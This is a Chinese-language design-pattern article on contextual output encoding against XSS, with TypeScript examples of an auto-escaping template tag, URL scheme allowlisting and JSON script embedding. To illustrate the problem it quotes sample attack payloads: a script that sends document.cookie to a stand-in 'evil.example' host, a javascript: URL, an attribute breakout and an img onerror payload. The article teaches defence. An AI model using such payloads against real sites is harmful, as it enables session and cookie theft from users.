---
title: 输出编码
slug: 输出编码
category: security
kind: pattern
summary: 在输出的那一刻，针对不受信任的数据被写入的确切上下文（HTML 文本、属性、URL、JavaScript、CSS）对它进行编码，使一个解释器永远只能把它当作数据。
aliases:
  - 上下文输出编码
  - 输出转义
  - 上下文自动转义
  - Contextual Output Encoding
  - Output Escaping
  - Contextual Auto-Escaping
tags:
  - xss
  - injection
  - owasp
  - web
related:
  - 输入验证
  - 参数化查询
  - 模板视图
  - 纵深防御
  - 默认安全
  - 沙箱
---
# 输出编码

## 概要

输出编码把不受信任的数据转换成一种形式，使接收它的解释器（浏览器的 HTML 解析器、一个 URL 解析器、一个 JavaScript 引擎）会把它作为字面文本显示或存储，而永远不会把它作为代码执行。编码取决于确切的输出上下文，并且发生在输出的时刻，而不是在数据到达的时候。它是对抗[跨站脚本](https://en.wikipedia.org/wiki/Cross-site_scripting)（XSS）的主要防御，也是对抗向任何基于文本的语言进行注入的一种通用技术。

## 别名

上下文输出编码（contextual output encoding）、输出转义（output escaping）、上下文自动转义（contextual auto-escaping，当一个模板引擎替你完成它时）。

## 意图

每当你为另一个解释器构建文本时，都保持代码与数据之间的边界完好无损，方法是转换每一个不受信任的值，使它无法改变它所嵌入的文档、命令或表达式的结构。

## 问题

以一个显示客户评论的商店产品页面为例。每一条评论都有一个显示名称、一个星级评分、一段正文，以及一个可选的指向评论者自己网站的链接。第一个模板拼接字符串：

```typescript
const card = `<div class="review"><a href="${review.website}">${review.author}</a><p>${review.body}</p></div>`;
```

一位评论者发布了一段包含 `<script>fetch('https://evil.example/?c='+document.cookie)</script>` 的正文。现在每一位打开这个页面的购物者都会在你的源之内运行攻击者的脚本，并能访问他们的会话、他们的购物车以及他们能够到达的任何页面。另一位评论者把自己的网站设置为 `javascript:alert(document.domain)`，它会在有人点击这个名字时运行。第三位使用显示名称 `" onmouseover="stealCart()`，从属性中突破出来。

团队的第一反应是在保存评论时剥离 `<script>` 标签。攻击者转而使用 `<img src=x onerror=...>`。然后团队剥离尖括号，于是一位评论者抱怨说“I <3 this kettle”变成了“I 3 this kettle”。同样的评论还被送入一个 JSON API、一份电子邮件摘要和一个 CSV 导出，它们各自有不同的危险字符。在输入时进行过滤无法知道数据将会去往的所有地方。

## 背景与制约因素

- **数据和代码共享同一个通道。** HTML、SQL、shell 命令和 URL 都是由特殊字符标记结构的文本。任何包含那些字符的值都可能改变结构。
- **危险取决于上下文。** 一个双引号在 HTML 文本中是无害的，在一个用双引号括起来的属性中则是致命的。一个冒号在一个路径中是无害的，在一个 URL 的开头则是危险的。
- **一个值会去往许多输出。** 同一段评论正文最终会出现在 HTML、JSON、电子邮件和 CSV 中。只有写入每一个输出的代码才知道它的规则。
- **合法的数据包含特殊字符。** 姓名中有撇号，评论中有和号和尖括号，而你必须保留它们。
- **开发者会忘记。** 一种依赖于在每一次插值时都记得调用一个函数的防御，迟早会被跳过。
- **有些输出必须允许标记。** 一个富文本编辑器有意地产生 HTML，而对它进行编码会破坏它。

## 解决方案

在不受信任的数据被写入一个结构化输出的地方，应用针对那个确切上下文的编码器。编码器把在这个上下文中有意义的字符替换为一种惰性的表示：在 HTML 中 `<` 变成 `&lt;`，在一个 URL 组件中一个空格变成 `%20`，在一个 JavaScript 字符串中一个双引号变成 `\u0022`。解释器把这种表示解码回原始字符，并把它当作数据对待。

遵循 OWASP XSS Prevention Cheat Sheet，主要的 HTML 上下文有：

- **HTML 正文文本**：把 `& < > " '` 编码为[字符实体引用](https://en.wikipedia.org/wiki/Character_encodings_in_HTML)。
- **带引号的 HTML 属性值**：同样的字符集，并且总是给属性加上引号。
- **URL 组件**（一个查询参数值）：用 `encodeURIComponent` 进行[百分号编码](https://en.wikipedia.org/wiki/Percent-encoding)。一个来自用户的完整 URL 还需要根据一个允许列表（`https:`、`mailto:`）检查它的协议，因为编码并不能让 `javascript:` 变得安全。
- **JavaScript 数据**：序列化为 JSON，并转义 `<`、`>`、`&` 以及行分隔符 U+2028 和 U+2029，然后从一个不可执行的 `<script type="application/json">` 块中读取它。
- **CSS**：避免把不受信任的数据放进样式上下文中；当无法避免时，使用一个严格的值允许列表。

有些上下文对于不受信任的数据永远都不安全，无论你如何对它进行编码：作为代码位于一个 `<script>` 主体之内、在事件处理器属性中、在标签名或属性名中，以及在 HTML 注释中。在设计中排除它们。

参与者有：

- **不受信任的值**：任何不是作为你代码中的常量而产生的东西，包括来自你自己数据库的数据。
- **输出上下文**：值所落入的语法位置。
- **编码器**：一个特定于那个上下文的函数。
- **渲染器**：知道每一个值的上下文并应用相匹配的编码器的模板或构建器，最好是自动地完成。

输出编码是[参数化查询](../参数化查询/)的一个近亲。两者都防止数据变成代码。一个参数化查询在一个单独的通道上发送数据，所以不需要任何编码；而输出编码则是当不存在单独的通道时你要做的事情，因为输出格式是一个单一的字符串。它也不同于[输入验证](../输入验证/)，后者决定你接受什么数据，也不同于 HTML 净化，后者有意地保留一些标记并移除其余的。

## 结构

```mermaid
flowchart LR
    DB[(Reviews DB)] -- raw text --> R[Renderer]
    R -- text context --> E1[HTML text encoder]
    R -- attribute context --> E2[Attribute encoder]
    R -- URL context --> E3[Scheme check and URL encoder]
    R -- script data --> E4[JSON serializer with escaping]
    E1 --> Page[HTML page]
    E2 --> Page
    E3 --> Page
    E4 --> Page
    DB -- raw text --> API[JSON API serializer]
    DB -- raw text --> CSV[CSV exporter with formula escaping]
```

数据库存储原始文本，不做任何改变。每一条输出路径在写入时都应用它自己的编码。HTML 渲染器为每一次插值选择一个编码器，JSON API 依赖于它的序列化器，而 CSV 导出器则防范电子表格公式注入。没有一条路径假定另一条路径已经让数据变得安全了。

## 示例

最安全的方法是一种默认进行编码的模板机制，使忘记成为不可能，而选择退出是可见的。这个 TypeScript 标签模板把每一个被插值的值都当作不受信任的文本，除非它已经是一个由同一个模块产生的 `SafeHtml` 值。

```typescript
const SAFE = Symbol("SafeHtml");

export interface SafeHtml { readonly [SAFE]: true; readonly value: string }

const trusted = (value: string): SafeHtml => ({ [SAFE]: true, value });
const isSafe = (v: unknown): v is SafeHtml => typeof v === "object" && v !== null && SAFE in v;

const HTML_ESCAPES: Record<string, string> = { "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" };

export function encodeHtml(text: string): string {
  return text.replace(/[&<>"']/g, (ch) => HTML_ESCAPES[ch]!);
}

type Interpolation = string | number | SafeHtml | readonly SafeHtml[] | null | undefined;

export function html(strings: TemplateStringsArray, ...values: Interpolation[]): SafeHtml {
  let out = strings[0]!;
  values.forEach((v, i) => {
    if (Array.isArray(v)) out += v.map((item: SafeHtml) => item.value).join("");
    else if (isSafe(v)) out += v.value;
    else if (v !== null && v !== undefined) out += encodeHtml(String(v));
    out += strings[i + 1]!;
  });
  return trusted(out);
}

// URLs from users: allowlist the scheme, then encode for the attribute.
export function safeUrl(raw: string, fallback = "#"): string {
  try {
    const url = new URL(raw);
    return url.protocol === "https:" || url.protocol === "http:" ? url.href : fallback;
  } catch {
    return fallback;
  }
}

// Data for client-side scripts: JSON in a non-executable block, with HTML-significant characters escaped.
export function jsonScript(id: string, data: unknown): SafeHtml {
  const json = JSON.stringify(data)
    .replace(/</g, "\\u003c").replace(/>/g, "\\u003e").replace(/&/g, "\\u0026")
    .replace(/\u2028/g, "\\u2028").replace(/\u2029/g, "\\u2029");
  return trusted(`<script type="application/json" id="${encodeHtml(id)}">${json}</script>`);
}
```

现在评论页面读起来就像普通的模板一样。每一个值都会被编码，除非一位程序员有意地传入一个 `SafeHtml`，而获得它的唯一途径是通过 `html` 或 `jsonScript`。由 `safeUrl` 返回的 URL 仍然是一个普通的字符串，所以 `html` 也会为属性对它进行编码。

```typescript
interface Review { id: string; author: string; rating: 1 | 2 | 3 | 4 | 5; body: string; website?: string }

function reviewCard(r: Review): SafeHtml {
  const name = r.website
    ? html`<a href="${safeUrl(r.website)}" rel="nofollow ugc noopener">${r.author}</a>`
    : html`<span>${r.author}</span>`;
  return html`<article class="review" data-review-id="${r.id}">
    <header>${name} rated it ${r.rating} of 5</header>
    <p>${r.body}</p>
  </article>`;
}

function reviewsSection(productSku: string, reviews: Review[]): string {
  return html`<section aria-label="Reviews for ${productSku}">
    ${reviews.map(reviewCard)}
    ${jsonScript("review-data", { sku: productSku, count: reviews.length })}
  </section>`.value;
}

const page = reviewsSection("KETTLE-01", [
  { id: "r1", author: "Dana O'Neil", rating: 5, body: "I <3 this kettle & so does my cat", website: "https://dana.example" },
  { id: "r2", author: "\" onmouseover=\"stealCart()", rating: 1, body: "<img src=x onerror=alert(1)>", website: "javascript:alert(1)" },
]);
// The second review renders as harmless visible text, and its link points to "#".
```

在客户端，用 `JSON.parse(document.getElementById("review-data")!.textContent!)` 读取 JSON，并用 `textContent` 插入文本，永远不要用 `innerHTML`。诸如 `textContent` 和 `setAttribute`（用于普通的、非 URL 的属性）之类的 DOM API 是安全的接收点，不需要手动编码。

## 何时使用

- 每当你构建包含任何不是作为字面量写在你的源代码中的值的 HTML、XML、URL、CSS 或 JavaScript 时。
- 当渲染来自你自己数据库的数据时。存储的数据在某个时刻来自用户，而存储型 XSS 是危害最大的一种。
- 当生成电子邮件、由 HTML 生成的 PDF、Markdown、LDAP 过滤器、CSV 文件或者另一个工具将会解析的日志行时。
- 当选择一个模板引擎或 UI 框架时。选择一个默认进行编码、并让原始输出显得醒目的。
- 当一个值从一个上下文移动到另一个上下文时，例如一个嵌入在一个属性之内的 URL，它需要按照正确的顺序进行分层编码。

## 何时不使用

- 对于 SQL。使用[参数化查询](../参数化查询/)；手工转义 SQL 字符串是脆弱的，并且依赖于数据库的字符集和设置。
- 对于你可以避开 shell 的 shell 命令。向进程 API 传递一个参数数组，而不是转义一个命令字符串。
- 在输入时。在输入时进行编码会损坏存储的数据，为一个上下文进行编码而数据却会去往许多上下文，并导致双重编码（`&amp;amp;`）。
- 对于你打算作为 HTML 渲染的、用户提供的富 HTML。使用一个解析标记并只保留允许的元素和属性的 HTML 净化器，或者在一个[沙箱](../沙箱/)中渲染它，例如一个沙箱化的 iframe。
- 在 DOM 或一个框架已经把值当作文本对待的地方（`textContent`、React 的 JSX 文本子节点）。再次进行编码会产生可见的实体代码。

## 权衡

| 优点 | 缺点 |
| --- | --- |
| 在唯一知道上下文的那个点上消除注入 | 每一个上下文都有它自己的规则，而选错编码器是一个无声的缺陷 |
| 在存储中精确地保留原始数据 | 每一条输出路径都必须应用它；一条被遗忘的路径就是一个漏洞 |
| 自动转义的模板让安全的路径成为默认 | 原始输出的逃生舱口会为了方便而被过度使用 |
| 适用于来自任何来源的数据，包括你自己的数据库 | 嵌套的上下文（一个位于一个脚本中的一个属性中的 URL）很容易出错 |
| 运行时代价低廉 | 对有意允许的标记没有帮助；净化是一种不同的工具 |

核心矛盾在于输出时刻的便利与正确之间。手动编码是灵活的，却会在有人第一次忘记时失败。自动的、上下文相关的编码默认是安全的，但在你需要原始输出时有时会令人沮丧。偏向自动的那一种，让逃生舱口变得醒目（React 把它命名为 `dangerouslySetInnerHTML` 是有原因的），并审查它的每一次使用。

## 实现要点

- **优先选择上下文自动转义。** 解析模板并推断每一次插值的上下文的引擎（Go 的 `html/template`、Google 的 Closure Templates）能捕获一个单一的 HTML 编码器会遗漏的错误。
- **总是给属性加上引号。** 没有引号的属性值可能会被一个空格打断，而一个针对带引号属性的实体编码器不会转义空格。
- **验证 URL 协议。** `encodeURIComponent` 对一个组件进行编码；它对阻止一个 `javascript:` URL 毫无作用。解析 URL 并为协议设置允许列表。
- **恰好编码一次。** 在存储中保持数据为原始形式，并在输出时进行编码。如果你看到 `&amp;amp;`，说明有人编码了两次。
- **留意 CSV。** 以 `=`、`+`、`-` 或 `@` 开头的值可能会作为电子表格公式运行。在导出时给它们加上一个单引号前缀，或者以其他方式使它们失去危害。
- **添加一个浏览器后盾。** 一个严格的[内容安全策略](https://en.wikipedia.org/wiki/Content_Security_Policy)和 Trusted Types API 能在编码被遗漏时限制损害。它们是第二层，而不是替代品。
- **用恶意的测试夹具进行测试。** 保留一组恶劣的字符串（引号、尖括号、`javascript:` URL、U+2028），并在测试中用它们渲染每一个模板。

## 已知应用

- React、Angular、Vue 和 Svelte 默认把被插值的值当作文本，并要求使用一个明确的、名称醒目的 API 来插入原始 HTML。
- Go 的 `html/template` 包执行上下文自动转义，为每一次插值选择 HTML、属性、URL、JavaScript 或 CSS 编码。
- Jinja2（当启用了自动转义时，正如 Flask 对 HTML 模板所做的那样）、Twig、Ruby on Rails 中的 ERB 以及 ASP.NET Core 中的 Razor 默认对输出进行转义。
- OWASP Java Encoder 项目为 Java 应用程序提供了特定于上下文的编码器。
- 基于 Chromium 的浏览器实现了 Trusted Types，当策略被强制执行时，它会让诸如 `innerHTML` 之类的危险 DOM 接收点拒绝普通字符串。

## 相关模式

- [输入验证](../输入验证/)：缩小进入的东西；输出编码则消除离开的东西的危害。两者你都需要，并且谁也不能取代谁。
- [参数化查询](../参数化查询/)：针对数据库的同一个目标，通过一个单独的数据通道而不是编码来实现。
- [模板视图](../模板视图/)：自动转义所属的表现层模式。
- [默认安全](../默认安全/)：自动转义的模板是教科书式的案例。
- [纵深防御](../纵深防御/)：把编码与内容安全策略和仅限 HTTP 的 cookie 搭配使用。
- [沙箱](../沙箱/)：当你必须把不受信任的标记作为标记来渲染时的替代方案。

## 参考文献与延伸阅读

- OWASP Cheat Sheet Series，“Cross Site Scripting Prevention Cheat Sheet”。<https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html>
- OWASP Cheat Sheet Series，“DOM based XSS Prevention Cheat Sheet”。<https://cheatsheetseries.owasp.org/cheatsheets/DOM_based_XSS_Prevention_Cheat_Sheet.html>
- MITRE，“CWE-79: Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting')”。<https://cwe.mitre.org/data/definitions/79.html>
- MITRE，“CWE-116: Improper Encoding or Escaping of Output”。<https://cwe.mitre.org/data/definitions/116.html>
- MDN Web Docs，“Trusted Types API”。<https://developer.mozilla.org/en-US/docs/Web/API/Trusted_Types_API>
- MDN Web Docs，“Content-Security-Policy”。<https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy>
- Tim Berners-Lee、Roy Fielding 和 Larry Masinter，“Uniform Resource Identifier (URI): Generic Syntax”，RFC 3986，2005 年。<https://www.rfc-editor.org/rfc/rfc3986>
- Michal Zalewski，*The Tangled Web: A Guide to Securing Modern Web Applications*，No Starch Press，2011 年。
- Wikipedia，“Cross-site scripting”。<https://en.wikipedia.org/wiki/Cross-site_scripting>
